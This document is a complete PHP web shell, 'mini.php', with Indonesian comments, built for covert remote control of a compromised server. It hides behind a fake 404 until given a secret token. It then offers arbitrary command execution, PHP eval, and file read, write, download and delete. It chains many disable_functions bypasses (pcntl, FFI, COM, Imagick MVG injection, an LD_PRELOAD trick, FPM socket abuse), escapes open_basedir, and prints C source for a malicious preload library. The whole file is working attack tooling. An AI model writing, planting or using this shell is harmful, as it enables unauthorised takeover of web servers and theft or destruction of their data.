<?php
/*
 * mini.php — compact multi-vector PHP shell (disable_functions bypass)
 * Auth: ?k=TOKEN atau header X-Token (ubah SECRET di bawah)
 * Actions:
 *   a=info                 — php/sapi/user/vector availability
 *   a=c&c=CMD              — exec via vector chain
 *   a=php&d=CODE           — eval PHP code (via temp include)
 *   a=ls&f=DIR             — list dir (j=1 untuk json)
 *   a=f&f=FILE             — read file
 *   a=w&f=FILE&d=DATA      — write file
 *   a=dl&f=FILE            — download
 *   a=del&f=FILE           — delete
 *   a=bdb                  — open_basedir bypass
 *   a=src                  — source .so preload
 * Override vector: v=direct:system|direct:passthru|direct:shell_exec|
 *   direct:exec|direct:popen|direct:proc_open|pcntl|fpm|com|ffi|imagick|preload
 * Preload butuh so=/path/dsh.so ; source dsh.c di a=src
 */
error_reporting(0);
@set_time_limit(0);
const SECRET = 'rin';   // <-- ganti sebelum deploy
const P = 'm';

$R = array_merge($_GET, $_POST);
$k = $R['k'] ?? ($_SERVER['HTTP_X_TOKEN'] ?? '');
if (!hash_equals(SECRET, (string)$k)) { http_response_code(404); exit('404'); }
$TOKEN = (string)$k;

/* ---------- utility ---------- */
function on($f) {
    static $d = null;
    if ($d === null) {
        $d = [];
        foreach (explode(',', (string)ini_get('disable_functions')) as $x) {
            $x = strtolower(trim($x));
            if ($x !== '') $d[$x] = 1;
        }
    }
    return function_exists($f) && !isset($d[strtolower($f)]);
}
function tn() { return rtrim(sys_get_temp_dir(), '/') . '/' . P . '_' . bin2hex(random_bytes(3)); }
function o_txt($s) {
    global $R;
    if (($R['j'] ?? '') === '1') { header('Content-Type: application/json'); echo json_encode($s); return; }
    header('Content-Type: text/plain; charset=utf-8');
    echo $s;
}
function o_json($a) {
    global $R;
    if (($R['j'] ?? '') === '1') { header('Content-Type: application/json'); echo json_encode($a, JSON_UNESCAPED_SLASHES); return; }
    header('Content-Type: text/plain');
    echo print_r($a, true);
}

/* ---------- open_basedir bypass ---------- */
function bdb() {
    $bd = (string)ini_get('open_basedir');
    if ($bd === '') return true;
    $n = P . '_bd_' . bin2hex(random_bytes(2));
    if (!@mkdir($n)) { @chdir(dirname($bd)); $n = '..'; }
    if (@chdir($n)) {
        for ($i = 0; $i < 16; $i++) {
            @ini_set('open_basedir', '..');
            if (!@chdir('..')) break;
            if (realpath(getcwd()) === '/') break;
        }
        $c = getcwd();
        if ($c !== false) { @ini_set('open_basedir', $c); return true; }
    }
    if (on('symlink') && on('readlink')) {
        $a = explode(PATH_SEPARATOR, $bd)[0];
        if ($a !== '' && @is_dir($a) && @is_writable($a)) {
            $l = rtrim($a, '/') . '/' . P . '_lnk_' . bin2hex(random_bytes(2));
            if (@symlink('/', $l)) { @ini_set('open_basedir', $bd . PATH_SEPARATOR . $l); if (@is_dir($l)) return true; }
        }
    }
    return false;
}

/* ---------- direct exec ---------- */
function v_direct($f, $c) {
    switch ($f) {
        case 'system': case 'passthru':
            ob_start(); $rc = 0; $f($c, $rc); return ob_get_clean();
        case 'shell_exec':
            $o = $f($c . ' 2>&1'); return is_string($o) ? $o : '';
        case 'exec':
            $o = []; $rc = 0; $f($c . ' 2>&1', $o, $rc); return implode("\n", $o);
        case 'popen':
            $h = $f($c . ' 2>&1', 'r'); if (!is_resource($h)) return null;
            $o = stream_get_contents($h); pclose($h); return $o !== false ? $o : null;
        case 'proc_open':
            $sp = [1 => ['pipe', 'w'], 2 => ['pipe', 'w']]; $p = [];
            $pr = $f($c, $sp, $p); if (!is_resource($pr)) return null;
            $o = stream_get_contents($p[1]) . stream_get_contents($p[2]);
            foreach ($p as $h) if (is_resource($h)) fclose($h);
            proc_close($pr); return $o;
    }
    return null;
}

/* ---------- pcntl ---------- */
function v_pcntl($c) {
    if (!on('pcntl_fork') || !on('pcntl_exec')) return null;
    if (!in_array(PHP_SAPI, ['cli', 'phpdbg'], true)) return null;
    $t = tn(); @touch($t);
    $pid = pcntl_fork(); if ($pid === -1) return null;
    if ($pid === 0) { @pcntl_exec('/bin/sh', ['-c', $c . ' >' . $t . ' 2>&1']); exit(127); }
    pcntl_waitpid($pid, $st);
    if (!pcntl_wifexited($st)) { @unlink($t); return null; }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

/* ---------- FFI ---------- */
function v_ffi($c) {
    if (!class_exists('FFI')) return null;
    $m = (string)ini_get('ffi.enable');
    $cli = in_array(PHP_SAPI, ['cli', 'phpdbg'], true);
    if (!in_array($m, ['true', '1'], true) && !($m === 'preload' && $cli)) return null;
    $t = tn(); @touch($t);
    try { $ffi = FFI::cdef('int system(const char *);'); $ffi->system($c . ' >' . $t . ' 2>&1'); }
    catch (Throwable $e) { @unlink($t); return null; }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

/* ---------- COM (Windows) ---------- */
function v_com($c) {
    if (!class_exists('COM') || stripos(PHP_OS, 'WIN') !== 0) return null;
    $o = sys_get_temp_dir() . '\\' . P . '_o.txt';
    try { (new COM('WScript.Shell'))->Run("cmd /c $c > $o 2>&1", 0, true); }
    catch (Throwable $e) { return null; }
    $r = @file_get_contents($o); @unlink($o);
    return is_string($r) ? $r : null;
}

/* ---------- Imagick MVG ---------- */
function v_imagick($c) {
    if (!class_exists('Imagick')) return null;
    $t = tn(); @touch($t);
    $m = tn() . '.mvg';
    $b = "push graphic-context\nviewbox 0 0 640 480\nimage Over 0,0 0,0 '|$c >$t 2>&1|'\npop graphic-context\n";
    if (@file_put_contents($m, $b) === false) return null;
    try { (new Imagick())->pingImage($m); } catch (Throwable $e) {}
    @unlink($m);
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

/* ---------- LD_PRELOAD via fork-trigger ---------- */
function v_preload($c, $so) {
    if (!$so || !@is_file($so)) return null;
    $mp = (string)ini_get('sendmail_path') !== '';
    $tr = [];
    if (on('error_log'))           $tr[] = function () { @error_log(P, 1, 'u@localhost'); };
    if ($mp && on('mail'))         $tr[] = function () { @mail('u@localhost', 's', 'b'); };
    if ($mp && on('mb_send_mail')) $tr[] = function () { @mb_send_mail('u@localhost', 's', 'b'); };
    if (on('gnupg_init'))          $tr[] = function () { @gnupg_init(); };
    if (on('libvirt_connect'))     $tr[] = function () { @libvirt_connect('test:///default', false); };
    if (!$tr) return null;
    $t = tn(); @touch($t);
    /* DSH_CMD: payload dari a=src ; PNC: payload pn.so/pn2.so */
    putenv('DSH_CMD=' . $c . ' >' . $t . ' 2>&1');
    putenv('PNC=' . $c . ' >' . $t . ' 2>&1');
    putenv('LD_PRELOAD=' . $so);
    foreach ($tr as $f) { try { $f(); } catch (Throwable $e) {} }
    putenv('LD_PRELOAD'); putenv('DSH_CMD'); putenv('PNC');
    /* poll: payload async (pn.so fork+detach) menulis output belakangan */
    if (on('usleep')) {
        $deadline = microtime(true) + 4;
        do {
            usleep(100000);
            clearstatcache(false, $t);
            $sz = @filesize($t);
        } while ($sz === 0 && microtime(true) < $deadline);
    }
    $o = @file_get_contents($t); @unlink($t);
    return is_string($o) ? $o : null;
}

/* ---------- FastCGI / FPM ---------- */
function fcgi_p($k, $v) {
    $kl = strlen($k); $vl = strlen($v);
    return ($kl < 128 ? chr($kl) : pack('N', $kl | 0x80000000))
         . ($vl < 128 ? chr($vl) : pack('N', $vl | 0x80000000)) . $k . $v;
}
function fcgi_call($sock, $p) {
    $s = @stream_socket_client('unix://' . $sock, $e, $es, 3); if (!$s) return null;
    stream_set_timeout($s, 15);
    $send = function ($t, $b) use ($s) { @fwrite($s, pack('CCnnCC', 1, $t, 1, strlen($b), 0, 0) . $b); };
    $send(1, pack('nC', 1, 1) . "\x00\x00\x00\x00\x00");
    $pb = ''; foreach ($p as $k => $v) $pb .= fcgi_p((string)$k, (string)$v);
    $send(4, $pb); $send(4, ''); $send(5, ''); @fflush($s);
    $out = ''; $err = '';
    /* fread di socket bisa short-read — loop sampai panjang penuh, kalau tidak parsing desync */
    $readn = function ($n) use ($s) {
        $r = '';
        while (strlen($r) < $n && !feof($s)) {
            $b = fread($s, $n - strlen($r));
            if ($b === false || $b === '') return $r !== '' ? $r : false;
            $r .= $b;
        }
        return $r;
    };
    while (!feof($s) && ($h = $readn(8)) !== false && strlen($h) === 8) {
        $u = unpack('Cv/Ct/nid/nl/Cp/Cr', $h); if ($u['v'] !== 1) break;
        $raw = ($u['l'] + $u['p']) > 0 ? $readn($u['l'] + $u['p']) : ''; if ($raw === false) break;
        $b = substr($raw, 0, $u['l']);
        if ($u['t'] === 6) $out .= $b;
        elseif ($u['t'] === 7) $err .= $b;
        elseif ($u['t'] === 3 || $u['t'] === 11) break;
    }
    $send(2, ''); fclose($s);
    if ($out === '' && $err === '') return null;
    $r = $out;
    if ($err !== '') $r .= ($r !== '' ? "\n" : '') . '[fcgi-stderr] ' . $err;
    return $r;
}
function fpm_socks() {
    $c = ['/run/php/php-fpm.sock', '/run/php-fpm.sock', '/var/run/php-fpm.sock', '/run/php/php.sock'];
    foreach (['8.4','8.3','8.2','8.1','8.0','7.4','7.3','7.2','7.1','7.0','5.6'] as $v) $c[] = "/run/php/php$v-fpm.sock";
    if (($u = @file_get_contents('/proc/net/unix')) !== false && preg_match_all('~(/\S*\.sock)$~m', $u, $m)) {
        $c = array_merge($c, array_filter($m[1], function ($p) { return stripos($p, 'fpm') !== false || stripos($p, 'php') !== false; }));
    }
    return array_values(array_unique(array_filter($c, function ($p) { return $p[0] === '/' && @file_exists($p) && !@is_dir($p); })));
}
function v_fpm_ok($r) {
    if (!is_string($r) || $r === '') return false;
    if (strpos($r, '[chain]') === 0) return false;            /* child jalan tapi vector-nya mati juga */
    if (preg_match('~^Status: [45]\d\d~m', $r)) return false; /* FPM error page (mis. PHP_VALUE ditolak) */
    return true;
}
function v_fpm($c) {
    global $TOKEN;
    $base = [
        'SCRIPT_FILENAME' => realpath(__FILE__) ?: __FILE__,
        'QUERY_STRING'    => 'k=' . rawurlencode($TOKEN) . '&a=c&nv=1&c=' . rawurlencode($c),
        'REQUEST_METHOD'  => 'GET',
        'REQUEST_URI'     => '/',
        'SERVER_PROTOCOL' => 'HTTP/1.1',
        'SERVER_SOFTWARE' => P . '/1',
        'REMOTE_ADDR'     => '127.0.0.1',
    ];
    foreach (fpm_socks() as $sock) {
        /* 1. tanpa PHP_VALUE — pool fpm sering tidak ter-hardening seperti mod_php */
        $r = fcgi_call($sock, $base);
        if (v_fpm_ok($r)) return $r;
        /* 2. dengan PHP_VALUE reset — hanya jalan di PHP lama / pool tertentu */
        $r = fcgi_call($sock, $base + ['PHP_VALUE' => "disable_functions=\nauto_prepend_file=\nopen_basedir=\n"]);
        if (v_fpm_ok($r)) return $r;
    }
    return null;
}

/* ---------- vector chain ---------- */
function chain($c) {
    global $R;
    $so   = (isset($R['so']) && $R['so'] !== '') ? (string)$R['so'] : null;
    $want = (isset($R['v'])  && $R['v']  !== '') ? (string)$R['v']  : null;
    $skip = !empty($R['nv']);

    $list = [];
    foreach (['system','passthru','shell_exec','exec','popen','proc_open'] as $f) {
        if (on($f)) $list[] = ["direct:$f", function ($c) use ($f) { return v_direct($f, $c); }];
    }
    if (in_array(PHP_SAPI, ['cli', 'phpdbg'], true)) $list[] = ['pcntl', 'v_pcntl'];
    $has_so = $so && @is_file($so);
    if ($has_so) $list[] = ['preload', function ($c) use ($so) { return v_preload($c, $so); }];
    if (!$skip) $list[] = ['fpm', 'v_fpm'];
    $list[] = ['com', 'v_com'];
    $list[] = ['ffi', 'v_ffi'];
    $list[] = ['imagick', 'v_imagick'];
    if (!$has_so) $list[] = ['preload', function ($c) use ($so) { return v_preload($c, $so); }];

    foreach ($list as $e) {
        $n = $e[0]; $fn = $e[1];
        if ($want !== null && $n !== $want && strpos($n, $want . ':') !== 0) continue;
        try { $o = $fn($c); } catch (Throwable $ex) { $o = null; }
        if (is_string($o)) return [$o, $n];
    }
    return [null, ''];
}

/* ---------- actions ---------- */
$a = (string)($R['a'] ?? 'info');
$c = (string)($R['c'] ?? '');
$d = (string)($R['d'] ?? '');
$f = (string)($R['f'] ?? '');

switch ($a) {
    case 'info':
        $exts = get_loaded_extensions(); sort($exts);
        $cands = [];
        foreach (['system','exec','passthru','shell_exec','popen','proc_open',
                  'pcntl_exec','pcntl_fork','mail','mb_send_mail','error_log','putenv',
                  'gnupg_init','libvirt_connect','symlink','link','readlink','chdir','ini_set','mkdir'] as $fn)
            $cands[$fn] = on($fn);
        o_json([
            'shell' => P . ' 1.0', 'php' => PHP_VERSION, 'sapi' => PHP_SAPI, 'os' => PHP_OS,
            'user' => get_current_user() . ':' . (function_exists('posix_getuid') ? posix_getuid() : '-')
                   . ':' . (function_exists('posix_getgid') ? posix_getgid() : '-'),
            'cwd' => getcwd(),
            'open_basedir' => (string)ini_get('open_basedir'),
            'disable_functions' => (string)ini_get('disable_functions'),
            'ffi.enable' => (string)ini_get('ffi.enable'),
            'sendmail_path' => (string)ini_get('sendmail_path'),
            'extensions' => $exts,
            'exec_candidates' => $cands,
            'fpm_sockets' => fpm_socks(),
            'hint' => 'a=c&c=CMD | a=php&d=CODE | a=src for .so source | preload needs so=/path.so',
        ]);
        break;

    case 'c':
        list($o, $vec) = chain($c);
        if ($o === null) {
            $direct = 0;
            foreach (['system','passthru','shell_exec','exec','popen','proc_open'] as $fn) if (on($fn)) $direct++;
            $diag = [
                'php=' . PHP_VERSION . ' sapi=' . PHP_SAPI,
                'direct=' . $direct . '/6',
                'pcntl=' . (on('pcntl_exec') ? 'on' : 'off'),
                'ffi=' . (string)ini_get('ffi.enable'),
                'fpm=' . (count(fpm_socks()) ?: '0') . ' sock',
                'sendmail=' . ((string)ini_get('sendmail_path') !== '' ? 'set' : 'empty'),
            ];
            o_txt("[chain] all vectors failed for: $c\n" . implode("\n", $diag) . "\n");
        } else {
            o_txt("[vector: $vec]\n$o");
        }
        break;

    case 'php':
        $code = $d;
        if (stripos($code, '<?php') === 0) $code = substr($code, 5);
        $t = tn() . '.php';
        if (@file_put_contents($t, "<?php\n" . $code) === false) {
            o_txt("php: temp write failed (basedir?). Coba a=bdb dulu, atau pakai vector fpm.\n");
            break;
        }
        ob_start();
        try { include $t; } catch (Throwable $e) { echo 'ERR: ' . $e->getMessage(); }
        $o = ob_get_clean();
        @unlink($t);
        o_txt($o);
        break;

    case 'ls':
        if (!is_dir($f)) { http_response_code(400); o_txt("not a dir: $f"); break; }
        $r = [];
        foreach (@scandir($f) ?: [] as $n) {
            if ($n === '.' || $n === '..') continue;
            $p = rtrim($f, '/') . '/' . $n;
            $r[$n] = ['type' => @is_dir($p) ? 'd' : 'f', 'perm' => substr(sprintf('%o', @fileperms($p) ?: 0), -4), 'size' => @filesize($p), 'mtime' => @filemtime($p)];
        }
        o_json($r);
        break;

    case 'f':
        $sz = @filesize($f);
        if ($sz !== false && $sz > 8 * 1024 * 1024) { http_response_code(413); o_txt("file too large: $sz bytes"); break; }
        $o = @file_get_contents($f);
        if ($o === false && (string)ini_get('open_basedir') !== '') { bdb(); $o = @file_get_contents($f); }
        if ($o === false) { http_response_code(400); o_txt("read failed: $f"); break; }
        o_txt($o);
        break;

    case 'w':
        $ok = @file_put_contents($f, $d);
        o_txt($ok === false ? "write failed: $f" : "wrote $ok bytes to $f");
        break;

    case 'dl':
        if (!@is_file($f)) { http_response_code(404); exit('404'); }
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($f) . '"');
        header('Content-Length: ' . @filesize($f));
        /* readfile sering masuk disable_functions — stream manual via fopen/fread */
        if (($h = @fopen($f, 'rb')) === false) { http_response_code(400); exit('read failed'); }
        while (!feof($h)) { $b = fread($h, 1 << 20); if ($b === '' || $b === false) break; echo $b; }
        fclose($h);
        exit;

    case 'del':
        o_txt(@unlink($f) ? "deleted $f" : "delete failed: $f");
        break;

    case 'bdb':
        $ok = bdb();
        o_txt($ok
            ? "bdb OK: cwd " . getcwd() . " basedir " . ini_get('open_basedir') . "\n"
            : "bdb failed (coba a=c dengan exec vector, atau vector fpm yang mengosongkan basedir per-request)\n");
        break;

    case 'src':
        header('Content-Type: text/plain; charset=utf-8');
        echo "/* gcc -shared -fPIC -o dsh.so dsh.c */\n"
           . "#include <stdlib.h>\n"
           . "/* guard: unset sebelum fork, supaya shell anak tidak re-trigger constructor (fork-loop) */\n"
           . "__attribute__((constructor)) static void dsh_init(void){\n"
           . "const char *c=getenv(\"DSH_CMD\");\n"
           . "unsetenv(\"DSH_CMD\"); unsetenv(\"LD_PRELOAD\");\n"
           . "if(c)system(c); exit(0);}\n";
        break;

    default:
        http_response_code(400);
        o_txt("unknown action: $a");
}
